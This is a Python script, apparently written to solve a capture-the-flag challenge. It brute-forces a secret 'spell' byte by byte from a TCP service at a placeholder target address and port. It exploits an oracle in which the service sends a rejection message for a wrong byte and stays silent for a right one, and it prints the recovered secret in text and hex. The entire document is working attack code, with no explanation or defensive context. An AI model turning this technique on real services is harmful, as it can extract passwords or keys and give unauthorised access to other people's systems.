
import socket
import sys

HOST = "<TARGET_IP>"
PORT = 39633

known_spell = b""

def check_byte(current_prefix, candidate):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((HOST, PORT))
        s.recv(4096) # Banner
        
        payload = current_prefix + bytes([candidate])
        s.send(payload)
        
        # If it rejects, it sends data immediately.
        # If it accepts, it waits for more.
        s.settimeout(0.3) 
        try:
            resp = s.recv(1024)
            if b"not seem to work" in resp:
                s.close()
                return False # Rejected
        except socket.timeout:
            # Timeout means it accepted the byte and is waiting!
            s.close()
            return True
            
        s.close()
    except Exception as e:
        print(f"Error: {e}")
    return False

print("Starting brute force...")

while True:
    found = False
    # Try printable first
    chars = list(range(32, 127)) + list(range(0, 256)) 
    # Remove duplicates while preserving order to prioritize printable
    chars = sorted(set(chars), key=lambda x: (0 if 32<=x<127 else 1, x))
    
    for b in chars:
        if check_byte(known_spell, b):
            known_spell += bytes([b])
            print(f"Found byte: {hex(b)} -> {known_spell}")
            found = True
            break
    
    if not found:
        print("No more bytes found (or end of spell).")
        break
        
print(f"Recovered Spell: {known_spell}")
print(f"Hex: {known_spell.hex()}")
